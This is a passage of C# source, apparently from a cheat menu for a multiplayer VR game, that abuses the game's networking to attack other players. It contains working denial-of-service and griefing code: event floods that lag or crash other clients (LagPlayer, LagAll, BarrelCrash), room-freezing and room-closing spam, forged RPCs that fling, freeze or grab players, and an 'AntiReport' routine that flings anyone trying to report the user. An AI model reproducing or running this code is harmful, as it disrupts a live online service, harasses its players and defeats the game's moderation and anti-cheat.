            else
                Notifications.SendFormat("red", "ERROR", "You must be guardian.");
        }
        public static void GuardianGrabGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (IsGuardian(Networking.LocalPlayer))
                {
                    GetNetworkViewFromVRRig(gunTarget).SendRPC("GrabbedByPlayer", RpcTarget.Others, true, false, false);
                    RPCProtection();
                }
                else
                    Notifications.SendFormat("red", "ERROR", "You must be guardian.");
                Grabbing.grabDelay = Time.time + 0.1f;
            }, new GunLibrary.GunSettings { when = () => Time.time > Grabbing.grabDelay });
        }

        public static void GuardianGrabAll()
        {
            if (rightGrab && Time.time > Grabbing.grabDelay)
            {
                Grabbing.grabDelay = Time.time + 0.1f;
                if (IsGuardian(Networking.LocalPlayer))
                {
                    foreach (var plr in Players.ActiveRigs)
                    {
                        if (!(!plr.isLocal))
                            continue;

                        GetNetworkViewFromVRRig(plr).SendRPC("GrabbedByPlayer", RpcTarget.Others, true, false, false);
                        RPCProtection();
                    }
                }
                else
                    Notifications.SendFormat("red", "ERROR", "You must be guardian.");
            }
        }
        public static void GuardianReleaseGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                if (IsGuardian(Networking.LocalPlayer))
                {
                    GetNetworkViewFromVRRig(gunTarget).SendRPC("DroppedByPlayer", RpcTarget.Others, new Vector3(0f, 0f, 0f));
                    RPCProtection();
                }
                else
                    Notifications.SendFormat("red", "ERROR", "You must be guardian.");

                releaseDelay = Time.time + 0.1f;
            }, new GunLibrary.GunSettings { when = () => Time.time > releaseDelay });
        }

        public static void GuardianReleaseAll()
        {
            if (rightTrigger > 0.5f && Time.time > releaseDelay)
            {
                releaseDelay = Time.time + 0.1f;
                if (IsGuardian(Networking.LocalPlayer))
                {
                    foreach (var plr in Players.ActiveRigs)
                    {
                        if (!(!plr.isLocal))
                            continue;

                        GetNetworkViewFromVRRig(plr).SendRPC("DroppedByPlayer", RpcTarget.Others, new Vector3(0f, 0f, 0f));
                        RPCProtection();
                    }
                }
                else
                    Notifications.SendFormat("red", "ERROR", "You must be guardian.");
            }
        }
        public static void GuardianFlingGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                SetVelocityPlayer(GetPlayerFromVRRig(gunTarget), new Vector3(0f, 19.9f, 0f));
                RPCProtection();
                flingDelay = Time.time + 0.1f;
            }, new GunLibrary.GunSettings { when = () => Time.time > flingDelay });
        }

        public static void GuardianFlingAll()
        {
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.1f;

                SetVelocityTargetGroup(RpcTarget.Others, new Vector3(0f, 19.9f, 0f));
                RPCProtection();
            }
        }

        public static void GuardianSpazPlayerGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > flingDelay)
                {
                    SetVelocityPlayer(lockTarget.GetPlayer(), RandomVector3(50f));
                    RPCProtection();
                    flingDelay = Time.time + 0.1f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianSpazAllPlayers()
        {
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.1f;
                SetVelocityTargetGroup(RpcTarget.Others, RandomVector3(50f));
                RPCProtection();
            }
        }
        public static void AntiReportFling()
        {
            if (Time.time > antiReportFlingDelay)
            {
                Safety.AntiReport((vrrig, position) =>
                {
                    antiReportFlingDelay = Time.time + 0.1f;
                    SetVelocityPlayer(GetPlayerFromVRRig(vrrig), (vrrig.transform.position - position) * 50f);
                    Notifications.SendFormat("purple", "ANTI-REPORT", "" + GetPlayerFromVRRig(vrrig).NickName + " attempted to report you, they have been flung.");
                });
            }
        }

        public static void GuardianPhysicalFreezeGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > flingDelay)
                {
                    SetVelocityPlayer(lockTarget.GetPlayer(), Vector3.zero);
                    RPCProtection();
                    flingDelay = Time.time + 0.1f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianPhysicalFreezeAll()
        {
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.1f;
                SetVelocityTargetGroup(RpcTarget.Others, Vector3.zero);
                RPCProtection();
            }
        }

        public static void GuardianBringPlayer(NetPlayer player)
        {
            if (Time.time > flingDelay)
            {
                SetVelocityPlayer(player, (References.BodyCollider.transform.position - GetVRRigFromPlayer(player).transform.position).normalized * 20f);
                RPCProtection();
                flingDelay = Time.time + 0.1f;
            }
        }

        public static void GuardianBringPlayerGun(NetPlayer player)
        {
            GunLibrary.Point(NewPointer =>
            {
                if (Time.time > flingDelay)
                {
                    SetVelocityPlayer(player, Vector3.Normalize(NewPointer.transform.position - GetVRRigFromPlayer(player).transform.position) * 50f);
                    RPCProtection();
                    flingDelay = Time.time + 0.2f;
                }
            });
        }

        public static void GuardianBringGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > flingDelay)
                {
                    SetVelocityPlayer(lockTarget.GetPlayer(), (References.BodyCollider.transform.position - lockTarget.transform.position).normalized * 20f);
                    RPCProtection();
                    flingDelay = Time.time + 0.1f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianBringAll()
        {
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.2f;
                foreach (var plr in Players.ActiveRigs)
                {
                    if (!(!plr.isLocal))
                        continue;

                    SetVelocityPlayer(GetPlayerFromVRRig(plr), (References.BodyCollider.transform.position - plr.transform.position).normalized * 20f);
                    RPCProtection();
                }
            }
        }

        public static void GuardianBringAwayGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > flingDelay)
                {
                    SetVelocityPlayer(lockTarget.GetPlayer(), (lockTarget.transform.position - References.BodyCollider.transform.position).normalized * 20f);
                    RPCProtection();
                    flingDelay = Time.time + 0.1f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianBringAwayAll()
        {
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.2f;
                foreach (var plr in Players.ActiveRigs)
                {
                    if (!(!plr.isLocal))
                        continue;

                    SetVelocityPlayer(GetPlayerFromVRRig(plr), (plr.transform.position - References.BodyCollider.transform.position).normalized * 20f);
                    RPCProtection();
                }
            }
        }

        public static void GuardianOrbitAll()
        {
            float scale = 5f;
            if (rightTrigger > 0.5f && Time.time > flingDelay)
            {
                flingDelay = Time.time + 0.2f;
                int index = 0;

                VRRig[] rigs = Players.ActiveRigs.Where(rig => !rig.isLocal).ToArray();
                foreach (VRRig rig in rigs)
                {
                    float offset = 360f / rigs.Length * index;
                    Vector3 targetPosition = References.HeadCollider.transform.position + new Vector3(MathF.Cos(offset + Time.time) * scale, 2, MathF.Sin(offset + Time.time) * scale);

                    SetVelocityPlayer(rig.GetPlayer(), (targetPosition - rig.transform.position) * 1f);
                    RPCProtection();
                    index++;
                }
            }
        }
        public static void GuardianGiveFlyGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > thingdeb)
                {
                    if (lockTarget.rightThumb.calcT > 0.5f)
                    {
                        SetVelocityPlayer(lockTarget.GetPlayer(), lockTarget.headMesh.transform.forward * Movement._flySpeed);
                        RPCProtection();
                    }
                    thingdeb = Time.time + 0.1f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void GuardianGiveFlyAll()
        {
            if (Time.time > thingdeb)
            {
                thingdeb = Time.time + 0.1f;
                foreach (var plr in Players.ActiveRigs.Where(plr => !plr.isLocal).Where(plr => plr.rightThumb.calcT > 0.5f))
                {
                    SetVelocityPlayer(GetPlayerFromVRRig(plr), plr.headMesh.transform.forward * Movement._flySpeed);
                    RPCProtection();
                }
            }
        }

        public static void GuardianPunchMod()
        {
            if (Time.time > thingdeb)
            {
                foreach (VRRig rig in Players.ActiveRigs)
                {
                    bool leftHand = Vector3.Distance(References.LeftHand.position, rig.headMesh.transform.position) < 0.25f;
                    bool rightHand = Vector3.Distance(References.RightHand.position, rig.headMesh.transform.position) < 0.25f;

                    if (!rig.isLocal && (leftHand || rightHand))
                    {
                        Vector3 vel = rightHand ? References.Player.RightHand.velocityTracker.GetAverageVelocity(true, 0) : References.Player.LeftHand.velocityTracker.GetAverageVelocity(true, 0);

                        SetVelocityPlayer(rig.GetPlayer(), vel);
                        thingdeb = Time.time + 0.1f;

                        if (Manager.GetIndex("Graphic Punch Mod").enabled)
                            Projectile.SendProjectile(ThrowableProjectiles.FindProjectile("Apple"), rig.headMesh.transform.position, Vector3.down * 600f, new Color32(100, 0, 0, 255));
                    }
                }
            }
        }

        public static void GuardianBoxing()
        {
            foreach (VRRig rig1 in Players.ActiveRigs)
            {
                if (Time.time < Projectile.GetBoxingDelay(rig1))
                    continue;

                foreach (var targetDirection in from rig2 in Players.ActiveRigs where rig2 != rig1 where Vector3.Distance(rig2.leftHandTransform.position, rig1.headMesh.transform.position) < 0.25f || Vector3.Distance(rig2.rightHandTransform.position, rig1.headMesh.transform.position) < 0.25f select (rig1.headMesh.transform.position - rig2.headMesh.transform.position) * 20f)
                {
                    SetVelocityPlayer(GetPlayerFromVRRig(rig1), targetDirection);
                    Projectile.SetBoxingDelay(rig1);
                }
            }
        }

        public static void GuardianBringAllGun()
        {
            GunLibrary.Point(NewPointer =>
            {
                if (Time.time > flingDelay)
                {
                    foreach (var plr in Players.ActiveRigs.Where(plr => !plr.isLocal))
                        SetVelocityPlayer(GetPlayerFromVRRig(plr), Vector3.Normalize(NewPointer.transform.position - plr.transform.position) * 50f);

                    RPCProtection();
                    flingDelay = Time.time + 0.2f;
                }
            });
        }

        public static void GuardianBringAwayAllGun()
        {
            GunLibrary.Point(NewPointer =>
            {
                if (Time.time > flingDelay)
                {
                    foreach (var plr in Players.ActiveRigs.Where(plr => !plr.isLocal))
                        SetVelocityPlayer(GetPlayerFromVRRig(plr), Vector3.Normalize(plr.transform.position - NewPointer.transform.position) * 50f);

                    RPCProtection();
                    flingDelay = Time.time + 0.2f;
                }
            });
        }

        public static void GuardianAntiStump()
        {
            if (Time.time > flingDelay)
            {
                foreach (VRRig rig in Players.ActiveRigs)
                {
                    if (!rig.isLocal)
                    {
                        Vector3 stump = new Vector3(-66f, 12f, -79f);
                        if (Vector3.Distance(stump, rig.transform.position) < 3f)
                        {
                            SetVelocityPlayer(rig.GetPlayer(), (rig.transform.position - stump).normalized * 20f);
                            flingDelay = Time.time + 0.2f;
                        }
                    }
                }
            }
        }
        public static void GuardianEffectSpamHands()
        {
            if (rightGrab)
            {
                if (Time.time > slamDel)
                {
                    if (IsGuardian(Networking.LocalPlayer))
                    {
                        GameMode.ActiveNetworkHandler.NetView.GetView.RPC(flip ? "ShowSlamEffect" : "ShowSlapEffects", RpcTarget.All, References.RightHand.position, new Vector3(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)));
                        RPCProtection();
                        flip = !flip;
                    }
                    else
                        Notifications.SendFormat("red", "ERROR", "You must be guardian.");

                    slamDel = Time.time + 0.05f;
                }
            }
            if (leftGrab)
            {
                if (Time.time > slamDel)
                {
                    if (IsGuardian(Networking.LocalPlayer))
                    {
                        GameMode.ActiveNetworkHandler.NetView.GetView.RPC(flip ? "ShowSlamEffect" : "ShowSlapEffects", RpcTarget.All, References.LeftHand.position, new Vector3(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)));
                        RPCProtection();
                        flip = !flip;
                    }
                    else
                        Notifications.SendFormat("red", "ERROR", "You must be guardian.");

                    slamDel = Time.time + 0.05f;
                }
            }
        }

        public static void GuardianEffectSpamGun()
        {
            GunLibrary.Point(NewPointer =>
            {
                if (Time.time > slamDel)
                {
                    if (IsGuardian(Networking.LocalPlayer))
                    {
                        GameMode.ActiveNetworkHandler.NetView.GetView.RPC(flip ? "ShowSlamEffect" : "ShowSlapEffects", RpcTarget.All, NewPointer.transform.position, new Vector3(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)));
                        RPCProtection();
                        flip = !flip;
                    }
                    else
                        Notifications.SendFormat("red", "ERROR", "You must be guardian.");

                    slamDel = Time.time + 0.05f;
                }
            });
        }

        private static float freezeAllDelay;
        public static bool muteOnFreeze;
        private static bool acknowledgedFreeze;
        public static void FreezeServer(float delay = 1f, int eventCount = 11, RaiseEventOptions options = null)
        {
            if (!Networking.InRoom) return;

            if (!acknowledgedFreeze)
            {
                acknowledgedFreeze = true;
                PromptSingle("Using mods that rely on freezing the server could not work unless a player leaves or joins. Just so you know.");
            }

            options ??= new RaiseEventOptions
            {
                Flags = new WebFlags(byte.MaxValue),
                TargetActors = new[] { -1 }
            };

            if (muteOnFreeze)
            {
                for (int i = 0; i < 10; i++)
                    VoiceControl.MuteTarget(options);
            }

            if (Time.time > freezeAllDelay)
            {
                for (int i = 0; i < eventCount; i++)
                    ManagerRegistry.NetworkingClient.OpRaiseEvent(200, new object[] { PluginInfo.DiscordInvite }, options, SendOptions.SendUnreliable);

                RPCProtection();
                freezeAllDelay = Time.time + delay;
            }
        }
        public static void CloseRoom()
        {
            if (!Networking.InRoom) return;
            if (Time.time < closeRoomDelay) return;

            closeRoomDelay = Time.time + 0.1f;

            for (int i = 0; i < 40; i++)
            {
                WebFlags flags = new WebFlags(byte.MaxValue);
                RaiseEventOptions options = new RaiseEventOptions
                {
                    Flags = flags,
                    Receivers = ReceiverGroup.All,
                    CachingOption = EventCaching.AddToRoomCacheGlobal
                };
                byte code = 51;
                PhotonNetwork.RaiseEvent(code, new object[] { PluginInfo.DiscordInvite }, options, SendOptions.SendUnreliable);
            }

            RPCProtection();
        }

        public static void ZaWarudo_enableMethod()
        {
            Libraries.Core.Assets.LoadSoundFromURL($"{PluginInfo.ServerResourcePath}/Audio/Mods/Overpowered/Timestop/start.ogg", "Audio/Mods/Overpowered/Timestop/start.ogg", clip => ZaWarudo_Start = clip);
            Libraries.Core.Assets.LoadSoundFromURL($"{PluginInfo.ServerResourcePath}/Audio/Mods/Overpowered/Timestop/end.ogg", "Audio/Mods/Overpowered/Timestop/end.ogg", clip => ZaWarudo_Stop = clip);
        }
        public static void ZaWarudo()
        {
            if (!Networking.InRoom) return;

            if (rightTrigger > 0.5f)
            {
                if (Manager.GetIndex("No Freeze Za Warudo").enabled)
                {
                    if (!Manager.GetIndex("No Freeze Za Warudo").enabled)
                        ViewSerialization.OverrideSerialization = () => false;

                    if (!zaWarudoTrigger)
                    {
                        if (ZaWarudo_StartCoroutineVariable != null)
                        {
                            Coroutines.instance.StopCoroutine(ZaWarudo_StartCoroutineVariable);
                            ZaWarudo_StartCoroutineVariable = null;
                        }

                        if (ZaWarudo_EndCoroutineVariable != null)
                        {
                            Coroutines.instance.StopCoroutine(ZaWarudo_StartCoroutineVariable);
                            ZaWarudo_EndCoroutineVariable = null;
                        }

                        ZaWarudo_StartCoroutineVariable = Coroutines.instance.StartCoroutine(ZaWarudo_StartCoroutine());
                    }

                    zaWarudoTrigger = true;

                    Movement.LowGravity();

                    if (!Manager.GetIndex("No Freeze Za Warudo").enabled)
                        FreezeServer();
                }
            }
            else
            {
                if (zaWarudoTrigger)
                {
                    if (ZaWarudo_StartCoroutineVariable != null)
                    {
                        Coroutines.instance.StopCoroutine(ZaWarudo_StartCoroutineVariable);
                        ZaWarudo_StartCoroutineVariable = null;
                    }

                    if (ZaWarudo_EndCoroutineVariable != null)
                    {
                        Coroutines.instance.StopCoroutine(ZaWarudo_EndCoroutineVariable);
                        ZaWarudo_EndCoroutineVariable = null;
                    }

                    ZaWarudo_EndCoroutineVariable = Coroutines.instance.StartCoroutine(ZaWarudo_StopCoroutine());
                }

                ViewSerialization.OverrideSerialization = null;
                zaWarudoTrigger = false;
            }
        }

        public static IEnumerator ZaWarudo_StartCoroutine()
        {
            Fun.PlayAudio(ZaWarudo_Start);
            yield return new WaitForSeconds(2.4f);

            float endWhiteFadeTime = Time.time;
            Vector3 originPoint = References.BodyCollider.transform.position;

            while (Time.time < endWhiteFadeTime + 0.2f)
            {
                float t = (Time.time - endWhiteFadeTime) / 0.2f;
                Fun.HueShift(Color.Lerp(Color.clear, Color.white, t));

                TeleportPlayer(originPoint + RandomVector3(t * 0.2f));

                yield return null;
            }

            float purpleFadeTime = Time.time;

            while (Time.time < purpleFadeTime + 2f)
            {
                float t = (Time.time - purpleFadeTime) / 2f;
                Fun.HueShift(Color.Lerp(Color.white, new Color32(120, 47, 196, 100), t));

                TeleportPlayer(originPoint + RandomVector3((1 - t) * 0.2f));

                yield return null;
            }

            TeleportPlayer(originPoint);

            Fun.HueShift(new Color32(120, 47, 196, 100));

            ZaWarudo_StartCoroutineVariable = null;
        }

        public static IEnumerator ZaWarudo_StopCoroutine()
        {
            Fun.PlayAudio(ZaWarudo_Stop);
            yield return new WaitForSeconds(0.5f);

            float purpleFadeTime = Time.time;

            while (Time.time < purpleFadeTime + 1f)
            {
                float t = Time.time - purpleFadeTime;
                Fun.HueShift(Color.Lerp(new Color32(120, 47, 196, 100), new Color32(120, 47, 196, 0), t));

                yield return null;
            }

            Fun.HueShift(Color.clear);

            ZaWarudo_EndCoroutineVariable = null;
        }
        public static void ApplyLagPower(int index)
        {
            lagIndex = index;
            lagAmount = LagAmounts[index];
            lagDelay = LagDelays[index];
        }
        public static void ApplyLagType(int index) => lagTypeIndex = index;

        public static void LagPlayer(object target)
        {
            if (!Networking.InRoom) return;
            if (Time.time < lagDebounce) return;

            if (target is VRRig rig) target = rig.GetPhotonPlayer();
            if (target is NetPlayer NetPlayer) target = NetPlayer.GetPlayer();

            lagDebounce = Time.time + lagDelay;

            byte eventIndex = LagEvent;
            object data = LagData;
            SendOptions sendOptions = SendOptions.SendUnreliable;
            RaiseEventOptions raiseEventOptions = RaiseEventOptions.Default;

            switch (target)
            {
                case RpcTarget rpcTarget:
                    raiseEventOptions.Receivers =
                        rpcTarget == RpcTarget.All ? ReceiverGroup.All :
                        rpcTarget == RpcTarget.MasterClient ? ReceiverGroup.MasterClient :
                        ReceiverGroup.Others;
                    break;

                case Player player:
                    raiseEventOptions.TargetActors = new[] { player.ActorNumber };
                    break;

                case int[] actorNumbers:
                    raiseEventOptions.TargetActors = actorNumbers;
                    break;
            }

            raiseEventOptions.CachingOption = EventCaching.DoNotCache;

            for (int i = 0; i < lagAmount; i++)
                ManagerRegistry.NetworkingClient.OpRaiseEvent(eventIndex, data, raiseEventOptions, sendOptions);

            RPCProtection();
        }

        public static void LagGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                LagPlayer(lockTarget.GetPlayer());
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void LagAll() =>
            LagPlayer(RpcTarget.Others);

        public static void LagAura()
        {
            if (!Networking.InRoom) return;
            List<int> nearbyPlayers = new List<int>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (Vector3.Distance(vrrig.transform.position, References.LocalRig.transform.position) < 4 && !vrrig.IsTagged())
                    nearbyPlayers.Add(GetPlayerFromVRRig(vrrig).ActorNumber);
                else if (nearbyPlayers.Contains(GetPlayerFromVRRig(vrrig).ActorNumber))
                    nearbyPlayers.Remove(GetPlayerFromVRRig(vrrig).ActorNumber);
            }

            if (nearbyPlayers.Count > 0)
                LagPlayer(nearbyPlayers);
        }

        public static void LagOnTouch()
        {
            if (!Networking.InRoom) return;

            List<int> touchedPlayers = new List<int>();

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!(!rig.IsLocal()))
                    continue;

                if (rig.IsBeingTouched())
                    touchedPlayers.Add(rig.GetPlayer().ActorNumber);
            }

            if (touchedPlayers.Count > 0)
                LagPlayer(touchedPlayers);
        }

        public static void BarrelFlingGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                    ThrowableProjectiles.SendBarrelProjectile(lockTarget.transform.position + Vector3.down * 0.2f, Vector3.up * 15000, Random.rotation, new RaiseEventOptions { TargetActors = new[] { lockTarget.GetPlayer().ActorNumber } });

                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }
        public static void BarrelFlingAll()
        {
            foreach (var TargetRig in Players.ActiveRigs.Where(TargetRig => !TargetRig.IsTagged()))
                ThrowableProjectiles.SendBarrelProjectile(lockTarget.transform.position + Vector3.down * 0.2f, Vector3.up * 15000, Random.rotation, new RaiseEventOptions { TargetActors = new[] { TargetRig.GetPlayer().ActorNumber } });
        }
        public static void BarrelObliterateGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                    ThrowableProjectiles.SendBarrelProjectile(lockTarget.transform.position + Vector3.down * 0.2f, lockTarget.bodyTransform.up * int.MaxValue, Quaternion.Euler(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)), new RaiseEventOptions { TargetActors = new[] { lockTarget.GetPlayer().ActorNumber } });

                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void BarrelObliterateAll()
        {
            foreach (var TargetRig in Players.ActiveRigs.Where(TargetRig => !TargetRig.IsTagged()))
                ThrowableProjectiles.SendBarrelProjectile(lockTarget.transform.position + Vector3.down * 0.2f, lockTarget.bodyTransform.up * int.MaxValue, Quaternion.Euler(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)), new RaiseEventOptions { TargetActors = new[] { TargetRig.GetPlayer().ActorNumber } });
        }
        public static void BarrelPunchMod()
        {
            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.isLocal && (Vector3.Distance(References.LeftHand.position, rig.headMesh.transform.position) < 0.25f || Vector3.Distance(References.RightHand.position, rig.headMesh.transform.position) < 0.25f))
                {
                    Vector3 targetDirection = rig.headMesh.transform.position - References.HeadCollider.transform.position;
                    ThrowableProjectiles.SendBarrelProjectile(rig.transform.position + (References.HeadCollider.transform.position - rig.headMesh.transform.position).normalized * 0.1f, targetDirection.normalized * 50f, Quaternion.Euler(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)), new RaiseEventOptions { TargetActors = new[] { NetPlayerToPlayer(rig.GetPlayer()).ActorNumber } });

                    if (Manager.GetIndex("Graphic Punch Mod").enabled)
                        Projectile.SendProjectile(ThrowableProjectiles.FindProjectile("Apple"), rig.headMesh.transform.position, Vector3.down * 600f, new Color32(100, 0, 0, 255));
                }
            }
        }

        public static void BarrelCrashGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null && lockTarget.GetPlayer() != null)
                    ThrowableProjectiles.SendBarrelProjectile(lockTarget.transform.position + Vector3.down * 0.2f, lockTarget.bodyTransform.up * 10000f, Quaternion.Euler(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)), new RaiseEventOptions { TargetActors = new[] { lockTarget.GetPlayer().ActorNumber } });

                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void BarrelCrashAll()
        {
            foreach (var TargetRig in Players.ActiveRigs.Where(TargetRig => !TargetRig.IsLocal() && !TargetRig.IsTagged() && TargetRig.GetPlayer() != null))
                ThrowableProjectiles.SendBarrelProjectile(TargetRig.transform.position + Vector3.down * 0.2f, TargetRig.bodyTransform.up * 10000f, Quaternion.Euler(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)), new RaiseEventOptions { TargetActors = new[] { TargetRig.GetPlayer().ActorNumber } });
        }

        public static void BarrelKickGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                {
                    Vector3 targetDirection = new Vector3(-71.33718f, 101.4977f, -93.09029f) - lockTarget.headMesh.transform.position;
                    ThrowableProjectiles.SendBarrelProjectile(lockTarget.transform.position + (lockTarget.headMesh.transform.position - new Vector3(-71.33718f, 101.4977f, -93.09029f)).normalized * 0.1f, targetDirection.normalized * 50f, Quaternion.identity, new RaiseEventOptions { TargetActors = new[] { lockTarget.GetPlayer().ActorNumber } });
                }

                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void BarrelKickAll()
        {
            foreach (VRRig TargetRig in Players.ActiveRigs)
            {
                if (TargetRig.IsTagged()) continue;

                Vector3 targetDirection = new Vector3(-71.33718f, 101.4977f, -93.09029f) - TargetRig.headMesh.transform.position;
                ThrowableProjectiles.SendBarrelProjectile(TargetRig.transform.position + (TargetRig.headMesh.transform.position - new Vector3(-71.33718f, 101.4977f, -93.09029f)).normalized * 0.1f, targetDirection.normalized * 50f, Quaternion.identity, new RaiseEventOptions { TargetActors = new[] { TargetRig.GetPlayer().ActorNumber } });
            }
        }

        public static void BarrelFlingTowardsGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                    ThrowableProjectiles.SendBarrelProjectile(lockTarget.transform.position + (References.HeadCollider.transform.position - lockTarget.headMesh.transform.position).normalized * 0.1f, (References.BodyCollider.transform.position - lockTarget.transform.position).normalized * 5000f, Quaternion.identity, new RaiseEventOptions { TargetActors = new[] { NetPlayerToPlayer(lockTarget.GetPlayer()).ActorNumber } });

                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void BarrelFlingTowardsAll()
        {
            foreach (var TargetRig in Players.ActiveRigs.Where(TargetRig => !TargetRig.IsTagged()))
                ThrowableProjectiles.SendBarrelProjectile(TargetRig.transform.position + (References.HeadCollider.transform.position - TargetRig.headMesh.transform.position).normalized * 0.1f, (References.BodyCollider.transform.position - TargetRig.transform.position).normalized * 5000f, Quaternion.identity, new RaiseEventOptions { TargetActors = new[] { NetPlayerToPlayer(TargetRig.GetPlayer()).ActorNumber } }, true);
        }

        public static void CityKickGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                    ThrowableProjectiles.SendBarrelProjectile(lockTarget.transform.position + (lockTarget.transform.position - new Vector3(-71.14215f, 13.73829f, -95.17883f)).normalized * 0.1f, (new Vector3(-71.14215f, 13.73829f, -95.17883f) - lockTarget.transform.position).normalized * 5000f, Quaternion.identity, new RaiseEventOptions { TargetActors = new[] { NetPlayerToPlayer(lockTarget.GetPlayer()).ActorNumber } });

                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void CityKickAll()
        {
            foreach (VRRig TargetRig in Players.ActiveRigs)
            {
                if (TargetRig.IsTagged()) continue;
                ThrowableProjectiles.SendBarrelProjectile(TargetRig.transform.position + (TargetRig.transform.position - new Vector3(-71.14215f, 13.73829f, -95.17883f)).normalized * 0.1f, (new Vector3(-71.14215f, 13.73829f, -95.17883f) - TargetRig.transform.position).normalized * 5000f, Quaternion.identity, new RaiseEventOptions { TargetActors = new[] { TargetRig.GetPlayer().ActorNumber } });
            }
        }
        public static bool IsModded(bool notify)
        {
            if (!Networking.InRoom) return false;
            bool modded = ManagerRegistry.NetworkSystem.GameModeString.Contains("MODDED_");
            if (!modded && notify && Time.time > notifyTime)
            {
                Notifications.SendFormat("red", "ERROR", "You are not in a modded gamemode. Use Utilla to create one, or join an already existing modded room.");
                notifyTime = Time.time + 1;
            }
            return modded;
        }

        public static IEnumerator AntiBanRoomDelay()
        {
            yield return new WaitUntil(() => Networking.InRoom);
            yield return new WaitForSeconds(0.5f);

            UpdateModdedLabel();
        }

        public static void UpdateModdedLabel()
        {
            Module label = Manager.GetIndex("Modded Label");
            if (label != null)
                label.displayName = IsModded(false) ? "You are in a modded lobby." : "You are not in a modded lobby.";
        }

        public static void NearbyFollowCommand(GorillaFriendCollider friendCollider, Player player)
        {
            ManagerRegistry.PhotonNetworkController.FriendIDList.Add(player.UserId);

            object[] groupJoinSendData = new object[2];
            groupJoinSendData[0] = ManagerRegistry.PhotonNetworkController.shuffler;
